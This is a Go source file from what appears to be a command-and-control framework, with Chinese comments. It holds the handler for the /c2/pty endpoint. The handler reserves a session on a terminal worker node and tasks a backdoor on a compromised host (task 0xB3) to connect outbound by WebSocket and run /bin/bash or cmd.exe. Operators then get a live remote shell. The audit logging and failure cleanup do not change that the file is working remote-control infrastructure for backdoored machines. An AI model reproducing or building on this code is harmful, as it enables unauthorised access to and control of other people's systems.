package api

import (
	"context"
	"strings"
	"time"

	"github.com/gin-gonic/gin"

	"xuantong/internal/master/registry"
	"xuantong/pkg/model"
	pb "xuantong/sdk/proto"
)

// ptyUnsupportedMsg 是节点类型不匹配时的统一提示。
const ptyUnsupportedMsg = "所选节点不是终端节点，无法承载超级终端"

// PTYTask 申请超级终端会话（POST /c2/pty）。
//
// 超级终端需要实时长连接，但承载它的不是主机所属的监听器节点——后门可以主动
// 对任意终端节点发起出站 WebSocket 连接。因此编排分五步：
//
//	① 解析目标终端节点（台账 kind=pty），确保它是可用节点；
//	② 校验主机与终端节点都支持会话密钥模式（fail-closed，不满足即拦截）；
//	③ 向该节点申请会话，拿到后门侧会话密钥与操作员侧凭证；
//	④ 经主机所属的 http_bind_worker 下发 0xB3 任务，任务内容带终端地址与密钥；
//	⑤ 把操作员凭证与终端地址回给浏览器，浏览器凭凭证直连终端节点。
//
// ④失败时回收已铸发的会话（凭证不留在内存里），并返回可读错误；
// 全程不下发无效任务，也不把节点接入密钥带给浏览器。
//
// 编排成功与失败都落审计：用户操作日志（谁申请的）＋系统日志（编排细节）。
func (h *Handler) PTYTask(c *gin.Context) {
	var params struct {
		Id     string `json:"id"`     // 主机 ID
		Worker string `json:"worker"` // 目标终端节点名（pty_worker 实例名）
		Exec   string `json:"exec"`   // 可执行路径（缺省按平台填）
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" {
		failJSON(c, 400, "参数错误！")
		return
	}

	operator := h.currentUser(c)
	role := h.currentRole(c)

	// ① 目标终端节点
	w, err := h.Registry.FindByName(params.Worker)
	if err != nil {
		h.auditPty(c, operator, params.Id, params.Worker, "申请超级终端失败：未指定可用的终端节点", false)
		failJSON(c, 400, "请选择一个可用的终端节点")
		return
	}
	if w.Kind != registry.KindPty {
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败：所选节点类型 "+w.Kind+" 不承载超级终端", false)
		failJSON(c, 400, ptyUnsupportedMsg)
		return
	}

	// ② 校验双方能力：终端面是破坏性切换，主机与终端节点都须支持会话密钥
	// 模式，不满足即拦截——不建立会话、不下发任务（fail-closed）。
	if err := h.ensurePtySessionKey(params.Id, w.Name); err != nil {
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败："+err.Error(), false)
		failJSON(c, 400, err.Error())
		return
	}

	// ③ 向终端节点申请会话
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	var rsp *pb.CreateSessionRsp
	err = h.Registry.CallPty(ctx, w.Name, func(client pb.PtyWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.CreateSession(ctx, &pb.CreateSessionReq{
			HostId: params.Id, Username: operator, Role: role,
		})
		return callErr
	})
	if err != nil {
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败：终端节点 "+w.Name+" 不可用："+err.Error(), false)
		failJSON(c, 500, "终端节点不可用："+err.Error())
		return
	}
	if rsp == nil || !rsp.Ok {
		msg := "终端节点拒绝建立会话"
		if rsp != nil && rsp.Message != "" {
			msg = rsp.Message
		}
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败："+msg, false)
		failJSON(c, 400, msg)
		return
	}
	if rsp.WsAddr == "" || rsp.BeaconKey == "" || rsp.OperatorToken == "" {
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败：终端节点返回的会话信息不完整", false)
		failJSON(c, 500, "终端节点返回的会话信息不完整")
		return
	}

	// ④ 经主机所属的监听器节点下发 0xB3：终端地址|后门侧密钥|可执行路径
	exec := params.Exec
	if exec == "" {
		exec = h.defaultShellFor(params.Id)
	}
	content := rsp.WsAddr + "|" + rsp.BeaconKey + "|" + exec
	ok, msg := h.sendTask(params.Id, "0xB3", content, operator)
	if !ok {
		// 任务没下发成功，回收已铸发的会话（凭证不留在内存里）
		h.closePtySession(w.Name, rsp.SessionId)
		h.auditPty(c, operator, params.Id, w.Name, "申请超级终端失败：任务未下发（"+msg+"）", false)
		failJSON(c, 400, msg)
		return
	}

	// ⑤ 交给浏览器：凭操作员凭证直连终端节点
	h.auditPty(c, operator, params.Id, w.Name, "为主机 "+params.Id+" 建立超级终端会话（终端节点 "+w.Name+"）", true)
	c.JSON(200, gin.H{
		"code":    200,
		"message": "会话已建立，请等待后门接入",
		"data": gin.H{
			"ws_addr":        rsp.WsAddr,
			"session_id":     rsp.SessionId,
			"operator_token": rsp.OperatorToken,
		},
	})
}

// auditPty 记录超级终端编排的审计：执行日志（谁、对哪台主机/哪个终端节点）
// + 系统日志（编排细节）。
func (h *Handler) auditPty(c *gin.Context, operator, hostID, nodeName, content string, ok bool) {
	message := ""
	if !ok {
		message = content
	}
	h.auditAs(operator, c.ClientIP(), model.AuditActionPTYOpen, "host", hostID, nodeName, content, ok, message)
	h.log(c.FullPath(), content)
}

// closePtySession 回收终端会话（编排失败时调用：凭证不留在内存里）。
func (h *Handler) closePtySession(nodeName, sessionID string) {
	if sessionID == "" || nodeName == "" {
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	_ = h.Registry.CallPty(ctx, nodeName, func(client pb.PtyWorkerServiceClient) error {
		_, err := client.CloseSession(ctx, &pb.SessionIdReq{SessionId: sessionID})
		return err
	})
}

// 缺省的可执行路径（操作员未指定时按主机平台选择）。
const (
	defaultShell = "/bin/bash" // Linux / macOS 被控端
	windowsShell = "cmd.exe"   // Windows 被控端
)

// defaultShellFor 按主机平台返回缺省的终端程序。
//
// master 不落主机数据，平台需向主机归属的监听器节点查 GetHostInfo；
// 查询失败时退回 /bin/bash（与旧行为一致，随后由 SendCommand 的归属校验兜底）。
func (h *Handler) defaultShellFor(hostID string) string {
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	var info *pb.HostInfoMsg
	err := h.callHost(ctx, hostID, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		info, callErr = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: hostID})
		return callErr
	})
	if err != nil || info == nil {
		return defaultShell
	}
	if strings.Contains(strings.ToLower(info.GetOsType()), "win") {
		return windowsShell
	}
	return defaultShell
}
